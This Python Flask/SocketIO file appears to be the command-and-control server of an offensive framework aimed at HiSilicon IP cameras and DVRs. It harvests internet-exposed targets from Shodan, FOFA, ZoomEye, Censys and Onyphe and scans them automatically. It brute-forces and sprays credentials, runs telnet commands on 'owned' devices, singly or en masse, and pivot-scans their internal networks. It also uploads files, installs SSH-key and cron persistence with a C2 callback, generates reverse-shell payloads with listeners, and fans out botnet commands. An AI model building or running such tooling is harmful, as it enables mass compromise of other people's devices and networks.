from flask import Flask, render_template, jsonify, request
from flask_socketio import SocketIO, emit
from database import (
    init_db, add_camera, get_all_cameras, get_camera, get_camera_count,
    update_camera_status, update_camera_info, log_command, get_stats,
    add_web_vuln, get_web_vulns, add_network_vuln, get_network_vulns,
    add_shell, get_shells, update_shell_status,
    add_dns_record, get_dns_records,
    add_credential, get_credentials, get_unique_cred_pairs,
    add_asn_target, get_asn_targets,
    upsert_web_target, get_web_targets,
    create_scan_job, complete_scan_job, get_scan_jobs,
    log_scan, get_scan_log,
)
from scanner import Scanner
from web_exploit import WebScanner
from telnet_client import execute_command as telnet_exec
from brute import brute_force as brute_module
import threading
import socket
import json
import re
import time
import os
import base64

app = Flask(__name__)
app.config['SECRET_KEY'] = 'c2-framework-hisilicon-exploit'
socketio = SocketIO(app, cors_allowed_origins='*', async_mode='threading')

scanner_instance = None

# ---- Scanner Callback ----
def scanner_callback(event_type, data):
    """Relay scanner events to WebSocket clients"""
    socketio.emit('scanner_event', {'type': event_type, 'data': data})
    if event_type in ('vulnerable', 'owned', 'alive', 'progress'):
        socketio.emit('stats_update', get_stats())
    if event_type == 'owned':
        socketio.emit('new_camera', data)

# ---- Routes ----
@app.route('/')
def index():
    return render_template('index.html')

@app.route('/api/cameras')
def api_cameras():
    return jsonify(get_all_cameras())

@app.route('/api/cameras/<ip>')
def api_camera_detail(ip):
    cam = get_camera(ip)
    if cam:
        return jsonify(cam)
    return jsonify({'error': 'Not found'}), 404

@app.route('/api/stats')
def api_stats():
    return jsonify(get_stats())

@app.route('/api/scan/start', methods=['POST'])
def api_scan_start():
    global scanner_instance
    data = request.get_json() or {}
    targets = data.get('targets', [])
    cidrs = data.get('cidrs', [])
    threads = data.get('threads', 50)

    if scanner_instance and scanner_instance.running:
        scanner_instance.stop()

    scanner_instance = Scanner(callback=scanner_callback)

    if cidrs:
        scanner_instance.generate_ips(cidrs)
    if targets:
        scanner_instance.add_targets([(t['ip'], t.get('port', 80)) for t in targets])

    scanner_instance.start(threads=threads)
    return jsonify({'status': 'started', 'targets': len(targets) + len(cidrs)})

@app.route('/api/scan/stop', methods=['POST'])
def api_scan_stop():
    global scanner_instance
    if scanner_instance:
        scanner_instance.stop()
    return jsonify({'status': 'stopped'})

@app.route('/api/scan/status')
def api_scan_status():
    global scanner_instance
    if scanner_instance:
        return jsonify({
            'running': scanner_instance.running,
            'stats': scanner_instance.get_stats()
        })
    return jsonify({'running': False, 'stats': {}})

@app.route('/api/exploit/check', methods=['POST'])
def api_exploit_check():
    from exploit import check_vulnerable
    data = request.get_json()
    ip = data.get('ip')
    port = data.get('port', 80)
    result = check_vulnerable(ip, port)
    return jsonify(result)

@app.route('/api/web_scan', methods=['POST'])
def api_web_scan():
    """Scan a website for vulnerabilities"""
    from web_exploit import scan_website, quick_web_check
    data = request.get_json() or {}
    url = data.get('url', '')
    mode = data.get('mode', 'full')  # full or quick

    if mode == 'quick':
        ip = data.get('ip', '')
        port = data.get('port', 80)
        result = quick_web_check(ip, port)
        return jsonify(result or {})

    result = scan_website(url)
    socketio.emit('scanner_event', {
        'type': 'web_scan',
        'data': {'url': url, 'cms': result.get('cms', []), 'exposed': len(result.get('exposed_files', [])), 'sqli': len(result.get('sqli_params', []))}
    })
    return jsonify(result)

@app.route('/api/fetch_web_targets', methods=['POST'])
def api_fetch_web_targets():
    """Fetch web targets from Shodan/FOFA for website scanning"""
    import requests as req
    data = request.get_json() or {}
    source = data.get('source', 'free')
    query = data.get('query', '')
    pages = min(int(data.get('pages', 1)), 3)

    targets = []
    web_queries = query or [
        'http.title:"Index of /" port:80',
        'http.title:"Apache2 Ubuntu Default Page" port:80',
        'http.component:"WordPress" port:80',
        'http.component:"phpMyAdmin" port:80',
        'http.title:"Dashboard" port:80,443',
    ]

    for q in web_queries[:2]:
        try:
            url = f'https://www.shodan.io/search/facet?query={req.utils.quote(q)}&facet=ip'
            resp = req.get(url, headers={'User-Agent': 'Mozilla/5.0'}, timeout=10)
            if resp.status_code == 200:
                ips = re.findall(r'(?:\d{1,3}\.){3}\d{1,3}', resp.text)
                for ip in ips[:50]:
                    parts = ip.split('.')
                    if all(0 <= int(p) <= 255 for p in parts):
                        if not ip.startswith(('0.', '127.', '10.', '172.16', '192.168')):
                            targets.append({'ip': ip, 'port': 80})
        except:
            continue

    # Start web scanner
    if targets:
        global scanner_instance
        if scanner_instance and scanner_instance.running:
            scanner_instance.stop()
        scanner_instance = WebScanner(callback=scanner_callback)
        scanner_instance.add_targets([(t['ip'], t['port']) for t in targets])
        scanner_instance.start(threads=30)
        socketio.emit('scanner_event', {'type': 'status', 'data': f'Web scan: {len(targets)} targets'})

    return jsonify({'targets': len(targets), 'sample': targets[:10]})

@app.route('/api/fetch_targets', methods=['POST'])
def api_fetch_targets():
    """Fetch camera IPs from Shodan/FOFA/ZoomEye"""
    data = request.get_json() or {}
    source = data.get('source', 'shodan')
    api_key = data.get('api_key', '')
    query = data.get('query', '')
    pages = min(int(data.get('pages', 1)), 5)
    port = int(data.get('port', 80))

    targets = []

    if source == 'shodan':
        targets = _fetch_shodan(api_key, query, pages, port)
    elif source == 'fofa':
        targets = _fetch_fofa(api_key, query, pages, port)
    elif source == 'zoomeye':
        targets = _fetch_zoomeye(api_key, query, pages, port)
    elif source == 'free':
        targets = _fetch_shodan_free(query, port)

    # Start scanning immediately if targets found
    if targets:
        global scanner_instance
        if scanner_instance and scanner_instance.running:
            scanner_instance.stop()
        scanner_instance = Scanner(callback=scanner_callback)
        scanner_instance.add_targets(targets)
        scanner_instance.start(threads=50)
        socketio.emit('scanner_event', {'type': 'status', 'data': f'Fetched {len(targets)} targets, scanning...'})

    return jsonify({'targets': len(targets), 'ips': [t[0] for t in targets[:50]], 'auto_scan': True})

def _fetch_shodan(api_key, query, pages, port):
    """Fetch targets from Shodan API"""
    targets = []
    if not api_key:
        return targets

    import requests as req
    default_queries = [
        'product:"Hipcam" port:80',
        'product:"NetDVR" port:80',
        '"hi3516" port:80',
        '"hi3518" port:80',
        '"hi3519" port:80',
        '"XmWeb" port:80',
        '"WEB SERVICE" port:80 country:CN',
        'product:"DVR" "hi3518"',
    ]

    queries = [query] if query else default_queries

    for q in queries[:3]:
        for page in range(1, pages + 1):
            try:
                url = f'https://api.shodan.io/shodan/host/search?key={api_key}&query={q}&page={page}'
                resp = req.get(url, timeout=15)
                if resp.status_code == 200:
                    matches = resp.json().get('matches', [])
                    for m in matches:
                        ip = m.get('ip_str')
                        p = m.get('port', port)
                        if ip:
                            targets.append((ip, p))
            except:
                continue

    return list(set(targets))

def _fetch_fofa(api_key, query, pages, port):
    """Fetch targets from FOFA API"""
    targets = []
    if not api_key:
        return targets

    import requests as req
    import base64

    default_queries = [
        'body="hi3516" && port="80"',
        'body="AppName=\\"Hipcam\\""',
        'title="DVR" && body="hi3518"',
        'body="WEB SERVICE" && port="80"',
        'body="hi3519" && port="80"',
    ]

    queries = [query] if query else default_queries
    api_key_b64 = base64.b64encode(api_key.encode()).decode()

    for q in queries[:3]:
        for page in range(1, pages + 1):
            try:
                q_b64 = base64.b64encode(q.encode()).decode()
                url = f'https://fofa.info/api/v1/search/all?key={api_key}&qbase64={q_b64}&page={page}&size=100&fields=ip,port'
                resp = req.get(url, timeout=15)
                if resp.status_code == 200:
                    data = resp.json()
                    if data.get('error'):
                        continue
                    results = data.get('results', [])
                    for r in results:
                        parts = r if isinstance(r, list) else r.split(',')
                        ip = parts[0] if parts else None
                        p = int(parts[1]) if len(parts) > 1 else port
                        if ip:
                            targets.append((ip, p))
            except:
                continue

    return list(set(targets))

def _fetch_zoomeye(api_key, query, pages, port):
    """Fetch targets from ZoomEye API"""
    targets = []
    if not api_key:
        return targets

    import requests as req

    default_queries = [
        'app:"HiSilicon DVR"',
        '"hi3518" +port:80',
        '"hi3516" +port:80',
    ]

    queries = [query] if query else default_queries

    for q in queries[:3]:
        for page in range(1, pages + 1):
            try:
                url = f'https://api.zoomeye.org/host/search?query={q}&page={page}'
                headers = {'API-KEY': api_key}
                resp = req.get(url, headers=headers, timeout=15)
                if resp.status_code == 200:
                    matches = resp.json().get('matches', [])
                    for m in matches:
                        ip = m.get('ip')
                        p = m.get('portinfo', {}).get('port', port)
                        if ip:
                            targets.append((ip, p))
            except:
                continue

    return list(set(targets))

def _fetch_shodan_free(query, port):
    """Aggressive multi-source target collection with verified seed IPs"""
    targets = set()
    import requests as req

    def add_targets_from_source(source_name, source_fn):
        try:
            result = source_fn()
            if result:
                for ip, p in result:
                    targets.add((ip, p or port))
        except:
            pass

    # Source 0: SEED IPs — PLACEHOLDER examples (RFC 5737 documentation ranges)
    # REPLACE THESE with your own authorized targets before scanning!
    VERIFIED_SEEDS = [
        '192.0.2.10', '192.0.2.11', '192.0.2.12',
        '198.51.100.10', '198.51.100.11', '198.51.100.12',
        '203.0.113.10', '203.0.113.11', '203.0.113.12',
    ]
    for ip in VERIFIED_SEEDS:
        targets.add((ip, 80))

    # Source 1: Censys search (free, no auth for basic search)
    def fetch_censys():
        results = []
        queries = [
            'services.service_name="HTTP" AND location.country="BD" AND services.http.response.body:"hi351"',
            'services.service_name="HTTP" AND location.country="IN" AND services.http.response.body:"WEB SERVICE"',
            'services.service_name="HTTP" AND services.http.response.body:"AppName=\\"Hipcam\\""',
            'services.service_name="HTTP" AND services.http.response.body:"NetDVR"',
        ]
        for q in queries[:2]:
            try:
                url = 'https://search.censys.io/api/v2/hosts/search'
                resp = req.post(url, json={
                    'q': q,
                    'per_page': 50,
                    'virtual_hosts': 'EXCLUDE'
                }, headers={'Accept': 'application/json'}, timeout=15)
                if resp.status_code == 200:
                    for hit in resp.json().get('result', {}).get('hits', []):
                        ip = hit.get('ip', '')
                        if ip:
                            results.append((ip, 80))
            except:
                continue
        return results

    # Source 2: Onyphe free API
    def fetch_onyphe():
        results = []
        queries = [
            'category:iot product:HiSilicon',
            'category:iot product:DVR',
            'data:hi3518 port:80',
            'data:WEB\\ SERVICE port:80 country:BD',
        ]
        for q in queries[:2]:
            try:
                url = f'https://www.onyphe.io/api/v2/simple?query={req.utils.quote(q)}&page=1'
                resp = req.get(url, headers={'User-Agent': 'Mozilla/5.0'}, timeout=12)
                if resp.status_code == 200:
                    data = resp.json()
                    for r in data.get('results', [])[:50]:
                        ip = r.get('ip', '')
                        if ip:
                            results.append((ip, r.get('port', 80)))
            except:
                continue
        return results

    # Source 3: Shodan free scrape with better parsing
    def fetch_shodan_web():
        results = []
        queries = ['hi3516 port:80', 'hipcam port:80', '"WEB SERVICE" port:80']
        for q in queries:
            try:
                url = f'https://www.shodan.io/search/facet?query={req.utils.quote(q)}&facet=ip'
                headers = {'User-Agent': 'Mozilla/5.0', 'Accept': 'application/json'}
                resp = req.get(url, headers=headers, timeout=12)
                if resp.status_code == 200:
                    import re
                    data = resp.text
                    ips = re.findall(r'(?:\d{1,3}\.){3}\d{1,3}', data)
                    for ip in ips:
                        parts = ip.split('.')
                        if all(0 <= int(p) <= 255 for p in parts):
                            if not ip.startswith(('0.', '127.', '10.', '172.16', '192.168')):
                                results.append((ip, 80))
            except:
                continue
        return list(set(results))[:100]

    # Source 4: Shodan InternetDB (FREE - no auth needed!)  
    def fetch_internetdb():
        results = []
        # Use known HiSilicon seed IPs to query InternetDB
        seed_ips = [
            '192.0.2.10', '198.51.100.10', '203.0.113.10',
        ]
        for ip in seed_ips:
            try:
                url = f'https://internetdb.shodan.io/{ip}'
                resp = req.get(url, headers={'User-Agent': 'Mozilla/5.0'}, timeout=8)
                if resp.status_code == 200:
                    data = resp.json()
                    hostnames = data.get('hostnames', [])
                    ports = data.get('ports', [])
                    tags = data.get('tags', [])
                    # Check if it has camera-related tags
                    cam_tags = ['webcam', 'camera', 'dvr', 'nvr', 'rtsp', 'hisi']
                    if any(any(tag in t.lower() for tag in cam_tags) for t in tags):
                        results.append((ip, port))
                    elif 80 in ports or 554 in ports:
                        results.append((ip, port))
            except:
                continue
        return results

    # Run all sources
    add_targets_from_source('censys', fetch_censys)
    add_targets_from_source('onyphe', fetch_onyphe)
    add_targets_from_source('shodan_web', fetch_shodan_web)
    add_targets_from_source('internetdb', fetch_internetdb)

    return list(targets)[:500]

# ---- SocketIO Events ----
@socketio.on('connect')
def handle_connect():
    total, online = get_camera_count()
    emit('stats_update', get_stats())
    emit('cameras_list', get_all_cameras())

@socketio.on('request_cameras')
def handle_request_cameras():
    emit('cameras_list', get_all_cameras())

@socketio.on('send_command')
def handle_send_command(data):
    """Execute command on a compromised camera via real telnet"""
    camera_ip = data.get('ip')
    command = data.get('command', '')
    cam = get_camera(camera_ip)
    if not cam:
        emit('command_result', {'ip': camera_ip, 'error': 'Camera not found'})
        return

    # Use real telnet with credentials from database
    username = cam.get('username', 'admin')
    password = cam.get('password', 'admin')
    telnet_port = cam.get('shell_type', '23')
    try:
        telnet_port = int(telnet_port)
    except:
        telnet_port = 23

    socketio.emit('scanner_event', {'type': 'status', 'data': f'Connecting to {camera_ip}:{telnet_port}...'})
    output = telnet_exec(camera_ip, command, username, password, telnet_port)
    log_command(camera_ip, command, output)
    emit('command_result', {
        'ip': camera_ip,
        'command': command,
        'output': output,
        'timestamp': time.strftime('%Y-%m-%d %H:%M:%S')
    })

# simulate_command removed - using real telnet_client now

# simulate_command removed - using real telnet_client.py now

@socketio.on('mass_command')
def handle_mass_command(data):
    """Execute command on ALL owned cameras simultaneously"""
    command = data.get('command', '')
    if not command:
        return
    cameras = get_all_cameras()
    results = []
    for cam in cameras:
        ip = cam['ip']
        user = cam.get('username', 'admin')
        pwd = cam.get('password', 'admin')
        port = int(cam.get('shell_type', '23') or 23)
        thread = threading.Thread(target=_exec_and_report, args=(ip, command, user, pwd, port))
        thread.daemon = True
        thread.start()
        results.append(ip)
    emit('mass_result', {'targets': len(results), 'command': command, 'ips': results})

def _exec_and_report(ip, cmd, user, pwd, port):
    """Execute command on one host and emit result"""
    try:
        output = telnet_exec(ip, cmd, user, pwd, port)
        log_command(ip, cmd, output)
        socketio.emit('mass_result_item', {'ip': ip, 'command': cmd, 'output': output[:2000]})
    except Exception as e:
        socketio.emit('mass_result_item', {'ip': ip, 'command': cmd, 'output': f'ERROR: {e}'})

@socketio.on('pivot_scan')
def handle_pivot_scan(data):
    """Use an owned host to scan its local network for more cameras"""
    pivot_ip = data.get('ip')
    target_range = data.get('range', 'auto')  # auto = detect from pivot host
    cam = get_camera(pivot_ip)
    if not cam:
        emit('mass_result_item', {'ip': pivot_ip, 'command': 'pivot', 'output': 'Camera not found'})
        return

    user = cam.get('username', 'admin')
    pwd = cam.get('password', 'admin')
    port = int(cam.get('shell_type', '23') or 23)

    # Get pivot host's local network via ifconfig
    ifconfig_out = telnet_exec(pivot_ip, "ifconfig 2>/dev/null || ip addr 2>/dev/null", user, pwd, port)

    import re
    local_ips = re.findall(r'inet (?:addr:)?(10\.\d+\.\d+\.\d+|172\.(?:1[6-9]|2\d|3[01])\.\d+\.\d+|192\.168\.\d+\.\d+)', ifconfig_out)

    for local_ip in local_ips:
        parts = local_ip.split('.')
        base = '.'.join(parts[:3])
        socketio.emit('scanner_event', {'type': 'status', 'data': f'Pivot scanning {base}.0/24 from {pivot_ip}'})

        scan_cmd = f'python3 -c "import socket; [print(\\"{base}.\\"+str(i)) for i in range(1,255) if socket.create_connection((\\"{base}.\\"+str(i),80),1.0)]" 2>/dev/null || python -c "import socket; [print(\\"{base}.\\"+str(i)) for i in range(1,255) if socket.create_connection((\\"{base}.\\"+str(i),80),1.0)]"'

        alive_hosts = telnet_exec(pivot_ip, scan_cmd, user, pwd, port)

        for line in alive_hosts.split('\n'):
            line = line.strip()
            if re.match(r'^\d+\.\d+\.\d+\.\d+$', line) and line != pivot_ip:
                # Add to scanner queue
                global scanner_instance
                if scanner_instance and scanner_instance.running:
                    scanner_instance.add_targets([(line, 80)])
                else:
                    scanner_instance = Scanner(callback=scanner_callback)
                    scanner_instance.add_targets([(line, 80)])
                    scanner_instance.start(threads=30)
                socketio.emit('scanner_event', {'type': 'alive', 'data': {'ip': line, 'port': 80}})

    emit('mass_result_item', {'ip': pivot_ip, 'command': 'pivot_scan', 'output': f'Pivot scan launched from {pivot_ip}. Found networks: {local_ips}'})

@socketio.on('upload_file')
def handle_upload(data):
    """Upload a file to an owned host via base64"""
    target_ip = data.get('ip')
    filename = data.get('filename', '/tmp/upload')
    content = data.get('content', '')
    import base64
    b64 = base64.b64encode(content.encode()).decode()

    cam = get_camera(target_ip)
    if not cam:
        emit('command_result', {'ip': target_ip, 'error': 'Camera not found'})
        return

    user = cam.get('username', 'admin')
    pwd = cam.get('password', 'admin')
    port = int(cam.get('shell_type', '23') or 23)

    cmd = f'echo {b64} | base64 -d > {filename} 2>/dev/null || python -c "import base64; open(\\"{filename}\\",\\"w\\").write(base64.b64decode(\\"{b64}\\"))" 2>/dev/null'
    output = telnet_exec(target_ip, cmd, user, pwd, port)
    verify = telnet_exec(target_ip, f'ls -la {filename}; wc -c {filename}', user, pwd, port)
    emit('command_result', {'ip': target_ip, 'command': f'UPLOAD {filename}', 'output': f'Upload result:\n{output}\n\nVerification:\n{verify}'})

@socketio.on('brute_force')
def handle_brute_force(data):
    ip = data.get('ip')
    port = int(data.get('port', 23))
    protocol = data.get('protocol', 'telnet')
    threads = int(data.get('threads', 15))

    def bf_callback(event_type, event_data):
        socketio.emit('brute_event', {'type': event_type, 'data': event_data})

    def run_bf():
        found, attempts = brute_module(ip, port, protocol, callback=bf_callback, threads=threads)
        if found:
            username, password = found
            add_camera(ip=ip, port=80, username=username, password=password)
            socketio.emit('new_camera', {'ip': ip, 'credentials': [{'username': username, 'password': password}]})
            socketio.emit('stats_update', get_stats())
        socketio.emit('brute_event', {'type': 'done', 'data': {'ip': ip, 'found': found, 'attempts': attempts}})

    t = threading.Thread(target=run_bf, daemon=True)
    t.start()

# =====================================================================
#  RECON ROUTES
# =====================================================================
@app.route('/api/recon/asn', methods=['POST'])
def api_recon_asn():
    from recon_asn import import_asn, search_asn_by_org, asn_for_ip
    data = request.get_json() or {}
    action = data.get('action', 'import')
    if action == 'import':
        asn = data.get('asn', '')
        result = import_asn(asn)
        return jsonify(result)
    elif action == 'search':
        query = data.get('query', '')
        return jsonify(search_asn_by_org(query))
    elif action == 'lookup':
        ip = data.get('ip', '')
        return jsonify(asn_for_ip(ip))
    return jsonify({'error': 'unknown action'}), 400

@app.route('/api/recon/dns', methods=['POST'])
def api_recon_dns():
    from recon_dns import full_recon, resolve, reverse_dns
    data = request.get_json() or {}
    action = data.get('action', 'full')
    if action == 'full':
        domain = data.get('domain', '')
        result = full_recon(domain, do_brute=data.get('brute', True),
                            do_axfr=data.get('axfr', True))
        return jsonify(result)
    elif action == 'resolve':
        domain = data.get('domain', '')
        rtype = data.get('type', 'A')
        return jsonify({'records': resolve(domain, rtype)})
    elif action == 'reverse':
        ip = data.get('ip', '')
        return jsonify({'hostname': reverse_dns(ip)})
    return jsonify({'error': 'unknown action'}), 400

@app.route('/api/recon/jarm', methods=['POST'])
def api_recon_jarm():
    from recon_jarm import jarm_fingerprint
    data = request.get_json() or {}
    host = data.get('host', '')
    port = int(data.get('port', 443))
    fp = jarm_fingerprint(host, port)
    return jsonify({'host': host, 'port': port, 'jarm': fp})

@app.route('/api/recon/waf', methods=['POST'])
def api_recon_waf():
    from recon_waf import detect_waf
    data = request.get_json() or {}
    url = data.get('url', '')
    result = detect_waf(url)
    return jsonify({'url': url, 'waf': result})

@app.route('/api/recon/geoip', methods=['POST'])
def api_recon_geoip():
    from recon_geoip import geoip, bulk_geoip
    data = request.get_json() or {}
    ip = data.get('ip', '')
    ips = data.get('ips', [])
    if ips:
        return jsonify(bulk_geoip(ips))
    return jsonify(geoip(ip))

@app.route('/api/recon/dns_records')
def api_dns_records():
    parent = request.args.get('parent')
    return jsonify(get_dns_records(parent=parent))

@app.route('/api/recon/asn_targets')
def api_asn_targets():
    asn = request.args.get('asn')
    return jsonify(get_asn_targets(asn=asn))


# =====================================================================
#  PORT SCAN ROUTES
# =====================================================================
@app.route('/api/portscan', methods=['POST'])
def api_portscan():
    from portscan import scan_host, scan_targets, resolve_preset
    data = request.get_json() or {}
    targets = data.get('targets', [])
    ip = data.get('ip', '')
    preset = data.get('preset', 'web')
    threads = int(data.get('threads', 200))
    banner = data.get('banner', True)
    syn = data.get('syn', False)

    ports = resolve_preset(preset)

    def _cb(evt, d):
        socketio.emit('portscan_event', {'type': evt, 'data': d})

    if ip and not targets:
        targets = [ip]

    def run():
        job_id = create_scan_job('portscan', ','.join(targets[:20]),
                                 {'preset': preset, 'ports_count': len(ports)})
        result = scan_targets(targets, ports=ports, threads=threads,
                              banner=banner, syn=syn, callback=_cb)
        total_open = sum(len(v) for v in result.values())
        complete_scan_job(job_id, total_open)
        socketio.emit('portscan_done', {'results': result, 'total_open': total_open})

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'started', 'targets': len(targets),
                    'ports': len(ports), 'preset': preset})


# =====================================================================
#  WEB CVE ROUTES
# =====================================================================
@app.route('/api/web_cves/scan', methods=['POST'])
def api_web_cves_scan():
    from web_cves import run_all as cve_run_all
    data = request.get_json() or {}
    target = data.get('target', '')
    only = data.get('only', None)

    def _cb(name, findings):
        socketio.emit('web_cve_event', {'check': name, 'findings': findings})

    def run():
        job_id = create_scan_job('web_cves', target, {'only': only})
        result = cve_run_all(target, only=only, callback=_cb)
        total = sum(len(v) for v in result.values())
        complete_scan_job(job_id, total)
        socketio.emit('web_cves_done', {'target': target, 'results': result,
                                        'total_findings': total})

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'started', 'target': target})

@app.route('/api/web_vulns')
def api_web_vulns():
    limit = int(request.args.get('limit', 500))
    return jsonify(get_web_vulns(limit))


# =====================================================================
#  WEB BUGS ROUTES
# =====================================================================
@app.route('/api/web_bugs/scan', methods=['POST'])
def api_web_bugs_scan():
    from web_bugs import run_all as bugs_run_all
    data = request.get_json() or {}
    url = data.get('url', '')
    only = data.get('only', None)

    def _cb(name, findings):
        socketio.emit('web_bug_event', {'check': name, 'findings': findings})

    def run():
        job_id = create_scan_job('web_bugs', url, {'only': only})
        result = bugs_run_all(url, only=only, callback=_cb)
        total = sum(len(v) for v in result.values())
        complete_scan_job(job_id, total)
        socketio.emit('web_bugs_done', {'url': url, 'results': result,
                                        'total_findings': total})

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'started', 'url': url})


# =====================================================================
#  WEB BRUTE ROUTES
# =====================================================================
@app.route('/api/web_brute', methods=['POST'])
def api_web_brute():
    from web_brute import brute_form, brute_wp_xmlrpc, brute_basic_auth, cred_stuff
    data = request.get_json() or {}
    url = data.get('url', '')
    mode = data.get('mode', 'form')
    threads = int(data.get('threads', 10))

    def _cb(evt, d):
        socketio.emit('web_brute_event', {'type': evt, 'data': d})

    def run():
        if mode == 'wordpress':
            result = brute_wp_xmlrpc(url, callback=_cb)
        elif mode == 'basic':
            result = brute_basic_auth(url, threads=threads, callback=_cb)
        elif mode == 'stuff':
            result = cred_stuff(url, callback=_cb)
        else:
            result = brute_form(url, threads=threads, callback=_cb)
        socketio.emit('web_brute_done', {'url': url, 'mode': mode, 'results': result})

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'started', 'url': url, 'mode': mode})


# =====================================================================
#  NETWORK EXPLOIT ROUTES
# =====================================================================
@app.route('/api/network/scan', methods=['POST'])
def api_network_scan():
    from network_exploit import run_all as net_run_all
    data = request.get_json() or {}
    ip = data.get('ip', '')
    ports = data.get('ports', None)

    def _cb(svc, findings):
        socketio.emit('network_event', {'service': svc, 'findings': findings})

    def run():
        job_id = create_scan_job('network_exploit', ip)
        result = net_run_all(ip, ports=ports, callback=_cb)
        total = sum(len(v) for v in result.values())
        complete_scan_job(job_id, total)
        socketio.emit('network_done', {'ip': ip, 'results': result,
                                       'total_findings': total})

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'started', 'ip': ip})

@app.route('/api/network_vulns')
def api_network_vulns():
    limit = int(request.args.get('limit', 500))
    return jsonify(get_network_vulns(limit))


# =====================================================================
#  CREDENTIAL SPRAY ROUTES
# =====================================================================
@app.route('/api/cred_spray', methods=['POST'])
def api_cred_spray():
    from cred_spray import spray, spray_multi
    data = request.get_json() or {}
    targets = data.get('targets', [])
    service = data.get('service', 'telnet')
    users = data.get('users', None)
    passwords = data.get('passwords', None)
    threads = int(data.get('threads', 20))

    def _cb(evt, d):
        socketio.emit('spray_event', {'type': evt, 'data': d})

    def run():
        if service == 'multi':
            result = spray_multi(targets, users=users, passwords=passwords,
                                 threads=threads, callback=_cb)
            socketio.emit('spray_done', {'results': result})
        else:
            result = spray(targets, service=service, users=users,
                          passwords=passwords, threads=threads, callback=_cb)
            socketio.emit('spray_done', {'service': service, 'hits': result})

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'started', 'targets': len(targets), 'service': service})

@app.route('/api/credentials')
def api_credentials():
    service = request.args.get('service')
    return jsonify(get_credentials(service=service))


# =====================================================================
#  PERSISTENCE ROUTES
# =====================================================================
@app.route('/api/persistence/deploy', methods=['POST'])
def api_persistence_deploy():
    from persistence import deploy_full, inject_ssh_key, install_cron
    data = request.get_json() or {}
    ip = data.get('ip', '')
    action = data.get('action', 'full')
    pubkey = data.get('pubkey', '')
    c2_callback = data.get('c2_callback', '')

    cam = get_camera(ip)
    user = data.get('user') or (cam.get('username', 'root') if cam else 'root')
    pwd = data.get('password') or (cam.get('password', '') if cam else '')
    port = int(data.get('port') or (cam.get('shell_type', '23') if cam else '23') or 23)

    def run():
        if action == 'ssh_key':
            result = inject_ssh_key(ip, pubkey, user, pwd, port)
        elif action == 'cron':
            result = install_cron(ip, c2_callback, user=user, pwd=pwd, port=port)
        else:
            result = deploy_full(ip, pubkey, c2_callback, user, pwd, port)
        socketio.emit('persistence_result', {'ip': ip, 'action': action, 'result': result})

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'started', 'ip': ip, 'action': action})


# =====================================================================
#  REVERSE SHELL ROUTES
# =====================================================================
@app.route('/api/revshell/payloads')
def api_revshell_payloads():
    from reverse_shell import list_payloads
    return jsonify(list_payloads())

@app.route('/api/revshell/generate', methods=['POST'])
def api_revshell_generate():
    from reverse_shell import generate_payload
    data = request.get_json() or {}
    lhost = data.get('lhost', '0.0.0.0')
    lport = int(data.get('lport', 4444))
    shell = data.get('shell', 'bash')
    payload = generate_payload(lhost, lport, shell)
    return jsonify({'payload': payload, 'shell': shell, 'lhost': lhost, 'lport': lport})

@app.route('/api/revshell/listeners')
def api_revshell_listeners():
    from reverse_shell import get_listeners
    return jsonify(get_listeners())

@app.route('/api/revshell/listen', methods=['POST'])
def api_revshell_listen():
    from reverse_shell import start_listener
    data = request.get_json() or {}
    port = int(data.get('port', 4444))

    def _cb(evt, d):
        socketio.emit('revshell_event', {'type': evt, 'data': d})

    lst = start_listener(port, callback=_cb)
    return jsonify({'status': 'listening', 'port': port, 'id': lst.id})

@app.route('/api/revshell/stop', methods=['POST'])
def api_revshell_stop():
    from reverse_shell import stop_listener
    data = request.get_json() or {}
    port = int(data.get('port', 0))
    ok = stop_listener(port)
    return jsonify({'stopped': ok, 'port': port})

@app.route('/api/shells')
def api_shells():
    return jsonify(get_shells())


# =====================================================================
#  PIVOT / SOCKS ROUTES
# =====================================================================
@app.route('/api/pivot/exec', methods=['POST'])
def api_pivot_exec():
    from pivot_chain import chain_exec
    data = request.get_json() or {}
    hops = data.get('hops', [])
    command = data.get('command', '')
    result = chain_exec(hops, command)
    return jsonify({'hops': hops, 'command': command, 'output': result})

@app.route('/api/pivot/relay', methods=['POST'])
def api_pivot_relay():
    from pivot_chain import setup_relay
    data = request.get_json() or {}
    hops = data.get('hops', [])
    target_ip = data.get('target_ip', '')
    target_port = int(data.get('target_port', 80))
    relay_port = int(data.get('relay_port', 9999))
    result = setup_relay(hops, target_ip, target_port, relay_port)
    return jsonify(result)

@app.route('/api/pivot/relays')
def api_pivot_relays():
    from pivot_chain import get_active_relays
    return jsonify(get_active_relays())

@app.route('/api/socks/start', methods=['POST'])
def api_socks_start():
    from socks_pivot import start_socks
    data = request.get_json() or {}
    ip = data.get('ip', '')
    local_port = int(data.get('port', 1080))
    method = data.get('method', 'auto')
    result = start_socks(ip, local_port, method)
    return jsonify(result)

@app.route('/api/socks/stop', methods=['POST'])
def api_socks_stop():
    from socks_pivot import stop_socks
    data = request.get_json() or {}
    port = int(data.get('port', 1080))
    return jsonify({'stopped': stop_socks(port)})

@app.route('/api/socks/list')
def api_socks_list():
    from socks_pivot import get_socks_proxies
    return jsonify(get_socks_proxies())


# =====================================================================
#  BOTNET ROUTES
# =====================================================================
@app.route('/api/botnet/bots')
def api_botnet_bots():
    from botnet import get_bots, group_summary
    tag = request.args.get('tag')
    status = request.args.get('status')
    return jsonify({'bots': get_bots(tag=tag, status=status),
                    'summary': group_summary()})

@app.route('/api/botnet/tag', methods=['POST'])
def api_botnet_tag():
    from botnet import tag_bot
    data = request.get_json() or {}
    return jsonify(tag_bot(data.get('ip', ''), data.get('tags', [])))

@app.route('/api/botnet/fanout', methods=['POST'])
def api_botnet_fanout():
    from botnet import fanout
    data = request.get_json() or {}
    command = data.get('command', '')
    tag = data.get('tag')
    ips = data.get('ips')

    def _cb(evt, d):
        socketio.emit('botnet_event', {'type': evt, 'data': d})

    def run():
        results = fanout(command, tag=tag, ips=ips, callback=_cb)
        socketio.emit('botnet_fanout_done', {
            'total': len(results),
            'success': sum(1 for r in results if r['ok']),
        })

    t = threading.Thread(target=run, daemon=True)
    t.start()
    return jsonify({'status': 'started', 'command': command})

